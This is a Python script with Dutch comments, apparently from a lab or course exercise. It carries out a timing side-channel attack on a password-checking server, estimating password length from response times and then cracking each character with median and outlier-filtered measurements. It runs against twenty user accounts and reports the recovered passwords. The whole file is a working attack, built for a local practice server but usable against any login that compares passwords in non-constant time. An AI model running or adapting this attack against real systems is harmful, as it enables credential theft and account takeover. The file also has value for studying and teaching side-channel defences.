"""
Quick test 5: Verbeterde timing attack met statistische analyse
Implementeert robuuste lengte detectie en karakter cracking met:
- Mediaan i.p.v. gemiddelde (minder gevoelig voor outliers)
- Standaard deviatie berekening
- Confidence scoring
- Meerdere metingen met outlier filtering
"""
from client import call_server
import time
import string
import statistics

print("=" * 80)
print("TIMING ATTACK v2: Met Statistische Analyse")
print("=" * 80)
print("NOTE: Make sure the server is running!")
print("=" * 80)
print()

# Alle mogelijke karakters (lowercase letters en cijfers)
CHARS = string.ascii_lowercase + string.digits

# Test met subset of alle gebruikers
USERS = [f'user{i}' for i in range(1, 21)]

class TimingMeasurement:
    """
    Class voor robuuste timing metingen met statistische analyse
    """
    
    @staticmethod
    def measure_multiple_samples(username, password, samples=5):
        """
        Meet meerdere samples en return statistische gegevens.
        Gebruikt mediaan i.p.v. gemiddelde om outliers te verminderen.
        """
        times = []
        result = None
        
        for _ in range(samples):
            start = time.time()
            result = call_server(username, password)
            elapsed = (time.time() - start) * 1000
            times.append(elapsed)
        
        # Sorteer voor mediaan en IQR berekening
        times_sorted = sorted(times)
        
        # Bereken statistieken
        median = statistics.median(times_sorted)
        mean = statistics.mean(times_sorted)
        
        # Standaard deviatie (alleen als we genoeg samples hebben)
        stdev = statistics.stdev(times_sorted) if len(times_sorted) > 1 else 0
        
        # Interquartile range (IQR) - robuuster dan stdev voor outliers
        if len(times_sorted) >= 4:
            q1 = statistics.median(times_sorted[:len(times_sorted)//2])
            q3 = statistics.median(times_sorted[len(times_sorted)//2:])
            iqr = q3 - q1
        else:
            iqr = 0
        
        return {
            'median': median,
            'mean': mean,
            'stdev': stdev,
            'iqr': iqr,
            'min': min(times_sorted),
            'max': max(times_sorted),
            'samples': times_sorted,
            'result': result
        }
    
    @staticmethod
    def measure_with_outlier_removal(username, password, samples=7):
        """
        Meet samples en verwijder outliers voor betrouwbaarder resultaat.
        Gebruikt IQR methode om outliers te detecteren.
        """
        times = []
        result = None
        
        for _ in range(samples):
            start = time.time()
            result = call_server(username, password)
            elapsed = (time.time() - start) * 1000
            times.append(elapsed)
        
        times_sorted = sorted(times)
        
        # Verwijder outliers met IQR methode
        if len(times_sorted) >= 4:
            q1 = statistics.median(times_sorted[:len(times_sorted)//2])
            q3 = statistics.median(times_sorted[len(times_sorted)//2:])
            iqr = q3 - q1
            
            # Outliers zijn waarden buiten [Q1 - 1.5*IQR, Q3 + 1.5*IQR]
            lower_bound = q1 - 1.5 * iqr
            upper_bound = q3 + 1.5 * iqr
            
            filtered_times = [t for t in times_sorted if lower_bound <= t <= upper_bound]
            
            # Als we te veel outliers hebben, gebruik originele data
            if len(filtered_times) >= samples // 2:
                times_sorted = filtered_times
        
        median = statistics.median(times_sorted)
        return median, result, len(times) - len(times_sorted)  # Return ook aantal verwijderde outliers

def detect_password_length(username, min_length=4, max_length=25, samples_per_length=5):
    """
    Detecteer wachtwoordlengte met statistische analyse.
    
    Strategie:
    1. Meet response tijd voor verschillende lengtes
    2. Gebruik mediaan i.p.v. gemiddelde (robuuster)
    3. De lengte met significant langere response tijd is waarschijnlijk correct
    4. Bereken confidence score gebaseerd op timing verschil
    """
    print("\nStap 1: Detecteer wachtwoordlengte met statistische analyse")
    print(f"  Testing lengtes {min_length}-{max_length} met {samples_per_length} samples elk...")
    
    length_stats = []
    
    for length in range(min_length, max_length + 1):
        test_pwd = 'x' * length
        stats = TimingMeasurement.measure_multiple_samples(username, test_pwd, samples=samples_per_length)
        
        length_stats.append({
            'length': length,
            'median': stats['median'],
            'mean': stats['mean'],
            'stdev': stats['stdev'],
            'iqr': stats['iqr']
        })
    
    # Sorteer op mediaan (niet gemiddelde!)
    length_stats.sort(key=lambda x: x['median'], reverse=True)
    
    best_length = length_stats[0]['length']
    best_median = length_stats[0]['median']
    second_median = length_stats[1]['median']
    
    # Bereken confidence: hoe groter het verschil, hoe zekerder
    timing_difference = best_median - second_median
    confidence = min(100, (timing_difference / second_median) * 100)
    
    print(f"\n  Top 5 kandidaten (gesorteerd op mediaan response tijd):")
    for i, stat in enumerate(length_stats[:5], 1):
        marker = " ← BESTE" if i == 1 else ""
        reliability = "laag" if stat['stdev'] > 2.0 else "gemiddeld" if stat['stdev'] > 1.0 else "hoog"
        print(f"    {i}. Lengte {stat['length']:2d}: "
              f"mediaan={stat['median']:6.2f}ms, "
              f"stdev={stat['stdev']:5.2f}ms "
              f"(betrouwbaarheid: {reliability}){marker}")
    
    print(f"\n  → Gedetecteerde lengte: {best_length} karakters")
    print(f"  → Confidence score: {confidence:.1f}%")
    print(f"  → Timing verschil met #2: {timing_difference:.2f}ms")
    
    return best_length, confidence

def crack_character_at_position(username, known_prefix, password_length, position):
    """
    Kraak één karakter op een specifieke positie met statistische analyse.
    
    Returns:
        tuple: (best_char, confidence_score, timing_data)
    """
    timings = []
    
    for char in CHARS:
        # Bouw test wachtwoord
        remaining = password_length - len(known_prefix) - 1
        test_password = known_prefix + char + ('x' * remaining)
        
        # Meet met outlier removal
        median, result, outliers_removed = TimingMeasurement.measure_with_outlier_removal(
            username, test_password, samples=7
        )
        
        timings.append({
            'char': char,
            'median': median,
            'outliers': outliers_removed,
            'result': result
        })
        
        # Check of we het volledige wachtwoord hebben gevonden
        if "Access Granted" in str(result):
            return char, 100.0, timings, True  # 100% confidence, gevonden!
    
    # Sorteer op mediaan response tijd
    timings.sort(key=lambda x: x['median'], reverse=True)
    
    best_char = timings[0]['char']
    best_time = timings[0]['median']
    second_time = timings[1]['median']
    
    # Bereken confidence score
    timing_diff = best_time - second_time
    confidence = min(100, (timing_diff / 10.0) * 100)  # 10ms = 100% confidence
    
    return best_char, confidence, timings, False

def crack_password_for_user(username):
    """
    Kraak het wachtwoord voor een gebruiker met statistische analyse.
    """
    print(f"\n{'='*80}")
    print(f"Cracking password for: {username}")
    print(f"{'='*80}")
    
    # Stap 1: Detecteer lengte
    password_length, length_confidence = detect_password_length(username, samples_per_length=5)
    
    if length_confidence < 50:
        print(f"  ⚠️  Waarschuwing: Lage confidence voor lengte detectie ({length_confidence:.1f}%)")
        print(f"  → Resultaat kan onbetrouwbaar zijn")
    
    # Stap 2: Kraak karakters
    print(f"\nStap 2: Kraak {password_length} karakters met statistische analyse...")
    
    cracked_password = ""
    confidence_scores = []
    
    for position in range(password_length):
        print(f"  Pos {position + 1}/{password_length}: ", end='', flush=True)
        
        best_char, confidence, timings, found = crack_character_at_position(
            username, cracked_password, password_length, position
        )
        
        if found:
            cracked_password += best_char
            print(f"'{best_char}' → '{cracked_password}' ✓ GEVONDEN!")
            return cracked_password, 100.0, True
        
        cracked_password += best_char
        confidence_scores.append(confidence)
        
        # Toon top 3 kandidaten
        print(f"'{best_char}' (conf: {confidence:5.1f}%) → '{cracked_password}'")
        print(f"       Top 3: ", end='')
        for i, t in enumerate(timings[:3]):
            sep = ", " if i < 2 else ""
            print(f"'{t['char']}':{t['median']:.1f}ms", end=sep)
        print()
    
    # Bereken overall confidence
    overall_confidence = statistics.mean(confidence_scores) if confidence_scores else 0
    
    # Verificatie
    print(f"\n  → Gekraakt wachtwoord: '{cracked_password}'")
    print(f"  → Overall confidence: {overall_confidence:.1f}%")
    print(f"  → Verificatie...", end=' ', flush=True)
    
    stats = TimingMeasurement.measure_multiple_samples(username, cracked_password, samples=5)
    
    if "Access Granted" in str(stats['result']):
        print("✓ CORRECT!")
        return cracked_password, overall_confidence, True
    else:
        print("✗ FOUT")
        
        # Probeer laatste karakter variaties als confidence laag was
        if overall_confidence < 70:
            print(f"  → Lage confidence, probeer laatste karakter variaties...")
            base = cracked_password[:-1]
            
            last_char_timings = []
            for char in CHARS:
                test_pwd = base + char
                median, result, _ = TimingMeasurement.measure_with_outlier_removal(
                    username, test_pwd, samples=5
                )
                
                if "Access Granted" in str(result):
                    print(f"  ✓ Gevonden: '{test_pwd}'")
                    return test_pwd, 100.0, True
                
                last_char_timings.append((char, median))
            
            # Beste alternatief
            last_char_timings.sort(key=lambda x: x[1], reverse=True)
            alternative = base + last_char_timings[0][0]
            print(f"  → Alternatief: '{alternative}'")
        
        return cracked_password, overall_confidence, False

# Main execution
print("Starting statistically robust password cracking attack...")
print("Using median instead of mean for better outlier resistance")
print()

# Check server connectivity
print("Testing server connectivity...")
stats = TimingMeasurement.measure_multiple_samples('user1', 'test', samples=3)
if "Could not connect" in str(stats['result']):
    print()
    print("⚠️  ERROR: Cannot connect to server!")
    print("Please start the server first with: python server.py")
    exit(1)
print("✓ Server is reachable")
print(f"  Baseline timing: median={stats['median']:.2f}ms, stdev={stats['stdev']:.2f}ms")

# Dictionary om resultaten op te slaan
results = {}
start_time = time.time()

# Kraak alle gebruikers
for user in USERS:
    try:
        password, confidence, success = crack_password_for_user(user)
        results[user] = {
            'password': password,
            'confidence': confidence,
            'success': success
        }
    except KeyboardInterrupt:
        print("\n\n⚠️  Cracking interrupted by user")
        break
    except Exception as e:
        print(f"\n⚠️  Error cracking {user}: {str(e)}")
        results[user] = {
            'password': 'ERROR',
            'confidence': 0,
            'success': False
        }

total_time = time.time() - start_time

# Print samenvatting
print("\n" + "=" * 80)
print("RESULTATEN: Met Statistische Analyse")
print("=" * 80)
print()
print(f"{'Username':<12} {'Wachtwoord':<25} {'Confidence':<12} {'Status':<10}")
print("-" * 80)

success_count = 0
high_confidence_count = 0

for user in USERS:
    if user in results:
        pwd = results[user]['password']
        conf = results[user]['confidence']
        success = results[user]['success']
        
        if success:
            status = "✓ CORRECT"
            success_count += 1
            if conf >= 70:
                high_confidence_count += 1
        else:
            status = "✗ FOUT"
        
        conf_str = f"{conf:.1f}%" if conf > 0 else "N/A"
        print(f"{user:<12} {pwd:<25} {conf_str:<12} {status:<10}")

print("-" * 80)
print()
print(f"Totaal tijd: {total_time:.1f} seconden ({total_time/60:.1f} minuten)")
print(f"Succesvol gekraakt: {success_count}/{len(USERS)} wachtwoorden")
print(f"Success rate: {success_count/len(USERS)*100:.1f}%")
print(f"High confidence (≥70%): {high_confidence_count}/{success_count}")
print()

if success_count == len(USERS):
    print("🎉 ALLE WACHTWOORDEN SUCCESVOL GEKRAAKT! 🎉")
elif success_count > len(USERS) * 0.8:
    print(f"✓ Uitstekend resultaat: {success_count}/{len(USERS)} gekraakt")
elif success_count > len(USERS) * 0.5:
    print(f"✓ Goed resultaat: {success_count}/{len(USERS)} gekraakt")
else:
    print(f"⚠ Matig resultaat: {success_count}/{len(USERS)} gekraakt")
    print("Mogelijke verbeteringen:")
    print("- Verhoog aantal samples (meer metingen)")
    print("- Voeg delay toe tussen metingen (verminder server load)")
    print("- Test op stabieler netwerk")

print()
print("=" * 80)
print("STATISTISCHE VERBETERINGEN:")
print("=" * 80)
print("✓ Mediaan gebruikt i.p.v. gemiddelde (robuuster tegen outliers)")
print("✓ Outlier detection met IQR methode")
print("✓ Confidence scoring per karakter")
print("✓ Standaard deviatie analyse voor betrouwbaarheid")
print("✓ Meerdere samples met filtering")
print("=" * 80)
